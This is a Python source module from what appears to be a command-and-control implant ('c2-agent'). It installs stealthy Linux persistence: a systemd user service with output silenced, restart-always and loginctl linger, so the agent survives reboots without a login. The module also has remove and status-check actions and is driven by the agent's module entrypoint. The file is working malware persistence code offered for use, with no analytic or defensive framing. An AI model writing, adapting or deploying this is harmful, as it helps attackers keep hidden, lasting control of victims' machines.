"""
Stealth persistence module for Linux.
Uses systemd --user with linger (survives reboots without login).
"""
import asyncio
import logging
import os
import subprocess
from pathlib import Path

logger = logging.getLogger("c2-agent.modules.persist.linux")


async def install(config: dict = None) -> bool:
    """Install persistence via systemd --user."""
    try:
        service_name = config.get("service_name", "c2-agent.service") if config else "c2-agent.service"
        user = os.getenv("USER", "")
        user_service_dir = Path.home() / ".config" / "systemd" / "user"
        user_service_dir.mkdir(parents=True, exist_ok=True)

        agent_path = config.get("agent_path") if config else Path(__file__).parent.parent.parent.parent.parent / "dist" / "linux" / "c2-agent-linux-*"
        if not agent_path:
            agent_path = Path(__file__).resolve().parent.parent.parent.parent / "agent" / "main.py"

        python_exe = config.get("python_exe", "/usr/bin/python3")
        service_content = f"""[Unit]
Description=C2 Agent
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart={python_exe} {agent_path}
Restart=always
RestartSec=30
StandardOutput=null
StandardError=null

[Install]
WantedBy=default.target
"""
        service_file = user_service_dir / service_name
        service_file.write_text(service_content)

        # Enable linger for the user (service runs without login session)
        subprocess.run(["loginctl", "enable-linger", user], check=False, capture_output=True)
        subprocess.run(["systemctl", "--user", "daemon-reload"], check=False, capture_output=True)
        subprocess.run(["systemctl", "--user", "enable", service_name], check=False, capture_output=True)
        subprocess.run(["systemctl", "--user", "start", service_name], check=False, capture_output=True)

        logger.info(f"Linux persistence installed: {service_name} (user={user})")
        return True
    except Exception as e:
        logger.error(f"Linux persistence install failed: {e}")
        return False


async def remove(config: dict = None) -> bool:
    """Remove persistence."""
    try:
        service_name = config.get("service_name", "c2-agent.service") if config else "c2-agent.service"
        subprocess.run(["systemctl", "--user", "stop", service_name], check=False, capture_output=True)
        subprocess.run(["systemctl", "--user", "disable", service_name], check=False, capture_output=True)
        svc = Path.home() / ".config" / "systemd" / "user" / service_name
        if svc.exists():
            svc.unlink()
        logger.info("Linux persistence removed")
        return True
    except Exception as e:
        logger.error(f"Linux persistence remove failed: {e}")
        return False


async def enum(config: dict = None) -> bool:
    """Check if persistence is active."""
    try:
        service_name = config.get("service_name", "c2-agent.service") if config else "c2-agent.service"
        result = subprocess.run(
            ["systemctl", "--user", "is-enabled", service_name],
            capture_output=True, text=True
        )
        return result.returncode == 0 and "enabled" in result.stdout.lower()
    except Exception:
        return False


async def run(agent, params: dict = None) -> dict:
    """Module entrypoint for agent.execute_module."""
    action = params.get("action", "install") if params else "install"
    config = params or {}

    if action == "install":
        success = await install(config)
    elif action == "remove":
        success = await remove(config)
    elif action == "enum":
        success = await enum(config)
    else:
        return {"success": False, "error": f"Unknown action: {action}"}

    return {"success": success}